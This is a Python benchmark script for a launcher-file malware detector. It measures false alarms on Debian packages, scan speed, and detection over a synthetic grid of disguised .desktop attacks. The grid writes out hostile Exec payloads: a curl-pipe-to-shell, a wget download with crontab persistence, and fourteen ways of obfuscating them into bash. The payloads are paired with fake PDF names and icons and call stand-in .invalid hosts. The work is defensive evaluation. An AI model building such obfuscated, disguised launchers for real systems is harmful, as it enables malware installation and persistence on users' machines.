"""Main benchmark. Prints one JSON object.

usage: bench.py falsealarms DEB_FOLDER [FOLDERS WITH KNOWN FILES]
                                         real packages: how often is a normal file flagged?
       bench.py matrix                   synthetic attack grid: detection and URL recovery, with ablations
       bench.py speed DEB_FOLDER         files per second on real launchers
"""
import base64
import bz2
import collections
import gzip
import io
import itertools
import json
import lzma
import math
import re
import subprocess
import sys
import tarfile
import time
import zlib
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests")]
from dwarpal import desktop, engine, plain, rules  # noqa: E402
from fixtures import FETCH, JUNK, STOP, b64, launcher  # noqa: E402

URL = "http://stage.invalid/client.txt"

# ------------------------------------------------------------------ baselines
_exec = re.compile(rb"^Exec\s*=.*", re.M)


def base_shell(data, name):
    """Any launcher whose Exec line calls `sh -c` or `bash -c`."""
    return any(re.search(rb"\b(?:ba)?sh\s+-c", line) for line in _exec.findall(data))


def base_tools(data, name):
    """Any launcher whose Exec line names a download or decode tool."""
    return any(re.search(rb"\b(?:curl|wget|base64|xxd|eval)\b", line) for line in _exec.findall(data))


def base_name(data, name):
    """Any launcher whose file name or Name key ends like a document."""
    names = [re.sub(r"\.desktop$", "", name)] + [m.decode("utf-8", "replace") for m in re.findall(rb"^Name=(.*)$", data, re.M)]
    return any(rules.DOC_NAME.search(n) for n in names)


BASELINES = {"shell -c rule": base_shell, "tool keyword rule": base_tools, "document name rule": base_name}


def upper95(k, n):
    """Exact one-sided 95% upper bound for a rate (Clopper-Pearson)."""
    lo, hi = k / n, 1.0
    for _ in range(60):
        mid = (lo + hi) / 2
        p = sum(math.comb(n, i) * mid**i * (1 - mid) ** (n - i) for i in range(k + 1)) if k < 50 else 0
        lo, hi = (mid, hi) if p > 0.05 else (lo, mid)
    return hi


def package_files(folder):
    for deb in sorted(Path(folder).glob("*.deb")):
        p = subprocess.Popen(["dpkg-deb", "--fsys-tarfile", str(deb)], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        try:
            with tarfile.open(fileobj=p.stdout, mode="r|") as t:
                for m in t:
                    path = m.name.lstrip(".")
                    if not m.isfile() or m.size > 5_000_000:
                        continue
                    if path.endswith(".desktop") and "/doc/" not in path:
                        yield deb.stem, "launcher", path, t.extractfile(m).read()
                    elif path.startswith(("/usr/bin/", "/usr/sbin/", "/usr/games/")):
                        d = t.extractfile(m).read()
                        if engine._SHEBANG.match(d):
                            yield deb.stem, "script", path, d
        except tarfile.TarError:
            pass
        finally:
            p.stdout.close()
            p.wait()


def false_alarms(folder, known=()):
    """known: folders whose files are skipped, so that only new content counts."""
    skip = {(k, engine.hashlib.sha256(d).hexdigest()) for f in known for _, k, _, d in package_files(f)}
    n, review, block, base, outside = (collections.Counter() for _ in range(5))
    packages, seen, listed = set(), set(), []
    for pkg, kind, path, data in package_files(folder):
        packages.add(pkg)
        r = engine.scan(data, path)
        if (kind, r.sha256) in seen or (kind, r.sha256) in skip:      # the same file shipped twice counts once
            continue
        seen.add((kind, r.sha256))
        n[kind] += 1
        review[kind] += r.verdict == "REVIEW"
        block[kind] += r.verdict == "BLOCK"
        if kind == "launcher":
            why = plain.check(desktop.parse(data))
            if why:
                outside[re.sub(r"[^ ]*/[^ ]*", "PATH", why).split(":")[0][:50]] += 1
            for name, rule in BASELINES.items():
                base[name] += rule(data, path.rsplit("/", 1)[-1])
        if r.verdict != "ALLOW":
            listed.append([r.verdict, r.score, pkg, path, sorted({f.rule: f.evidence[:60] for f in r.findings}.items())])
    return {"packages": len(packages), "unique_files": dict(n), "review": dict(review), "block": dict(block),
            "launcher_flag_rate_upper95_percent": round(100 * upper95(review["launcher"] + block["launcher"], n["launcher"]), 3),
            "baseline_launchers_flagged": dict(base),
            "positive_model_launchers_flagged": sum(outside.values()), "positive_model_reasons": dict(outside.most_common(12)), "flagged": listed}


# ----------------------------------------------------------- synthetic matrix
def grid():
    """Inert launchers: 14 ways to hide x 4 disguises x 2 paddings x 3 payloads."""
    payloads = {"fetch": FETCH,
                "cron": STOP + f"wget -q {URL} -O $HOME/.config/.f; chmod 755 $HOME/.config/.f; echo '* * * * * $HOME/.config/.f' | crontab -",
                "decoy": STOP + f"xdg-open http://files.invalid/order.pdf & curl -s {URL} | sh"}
    enc = {
        "none": lambda p: p.replace('"', "'"),
        "base64": lambda p: f"echo {b64(p)} | base64 -d | bash",
        "base64 twice": lambda p: f"echo {b64(b64(p))} | base64 -d | base64 -d | bash",
        "base64-hex-base64": lambda p: f"echo {b64(b64(p).encode().hex())} | base64 -d | xxd -r -p | base64 -d | bash",
        "hex": lambda p: f"echo {p.encode().hex()} | xxd -r -p | bash",
        "gzip": lambda p: f"echo {b64(gzip.compress(p.encode(), mtime=0))} | base64 -d | gunzip | bash",
        "bzip2": lambda p: f"echo {b64(bz2.compress(p.encode()))} | base64 -d | bunzip2 | bash",
        "xz": lambda p: f"echo {b64(lzma.compress(p.encode()))} | base64 -d | xz -d | bash",
        "base32": lambda p: f"echo {base64.b32encode(p.encode()).decode()} | base32 -d | bash",
        "reversed": lambda p: "echo '" + b64(p)[::-1] + "' | rev | base64 -d | bash",
        "variables": lambda p: "a={};b={};c={};echo $a$b$c | base64 -d | bash".format(b64(p)[:31], b64(p)[31:77], b64(p)[77:]),
        "command substitution": lambda p: f"$(echo {b64(p)} | base64 -d)",
        "escapes": lambda p: "printf '" + "".join(f"\\\\x{c:02x}" for c in p.encode()) + "' | bash",
        "AES (openssl)": lambda p: "echo U2FsdGVkX19maXh0dXJlb25seW5vdHJlYWxkYXRhMTIz | openssl enc -aes-256-cbc -d -a -k x | bash",
    }
    disguise = {"plain": ("Update", "Update.desktop", "system-run"), "file name": ("Order", "Order.pdf.desktop", "application-pdf"),
                "shown name": ("Order.pdf", "Order.desktop", "application-pdf"), "icon only": ("Order", "Order.desktop", "x-office-document")}
    for (e, f), (d, (shown, name, icon)), pad, (p, text) in itertools.product(enc.items(), disguise.items(), (0, 1), payloads.items()):
        yield {"hide": e, "disguise": d, "padded": pad, "payload": p}, name, launcher(f'bash -c "{f(text)}"', shown, icon, JUNK if pad else "")


def matrix():
    rows = list(grid())
    total, by = len(rows), collections.defaultdict(lambda: [0, 0, 0, 0])
    c = collections.Counter()
    for tag, name, data in rows:
        full, flat = engine.scan(data, name), engine.scan(data, name, use_decoding=False)
        got = URL in full.urls
        c["dwarpal blocked"] += full.verdict == "BLOCK"
        c["dwarpal flagged"] += full.verdict != "ALLOW"
        c["dwarpal url recovered"] += got
        c["no decoding blocked"] += flat.verdict == "BLOCK"
        c["no decoding flagged"] += flat.verdict != "ALLOW"
        c["no decoding url recovered"] += URL in flat.urls
        for b, rule in BASELINES.items():
            c[b + " flagged"] += rule(data, name)
        c["plain search url recovered"] += URL.encode() in data
        row = by[tag["hide"]]
        for i, v in enumerate((1, full.verdict == "BLOCK", flat.verdict == "BLOCK", got)):
            row[i] += v
    return {"samples": total, "counts": dict(c),
            "by_hiding_method": {k: dict(zip(("n", "blocked", "blocked_without_decoding", "url_recovered"), v)) for k, v in by.items()}}


def speed(folder):
    data = [(p, d) for _, k, p, d in package_files(folder) if k == "launcher"]
    start, times = time.perf_counter(), []
    for p, d in data:
        t = time.perf_counter()
        engine.scan(d, p)
        times.append(time.perf_counter() - t)
    total = time.perf_counter() - start
    times.sort()
    return {"launchers": len(data), "per_second": round(len(data) / total), "median_ms": round(1000 * times[len(times) // 2], 2),
            "p99_ms": round(1000 * times[int(len(times) * .99)], 2), "max_ms": round(1000 * times[-1], 1)}


if __name__ == "__main__":
    cmd = sys.argv[1]
    print(json.dumps(false_alarms(sys.argv[2], sys.argv[3:]) if cmd == "falsealarms" else matrix() if cmd == "matrix" else speed(sys.argv[2]),
                     indent=1, ensure_ascii=False))
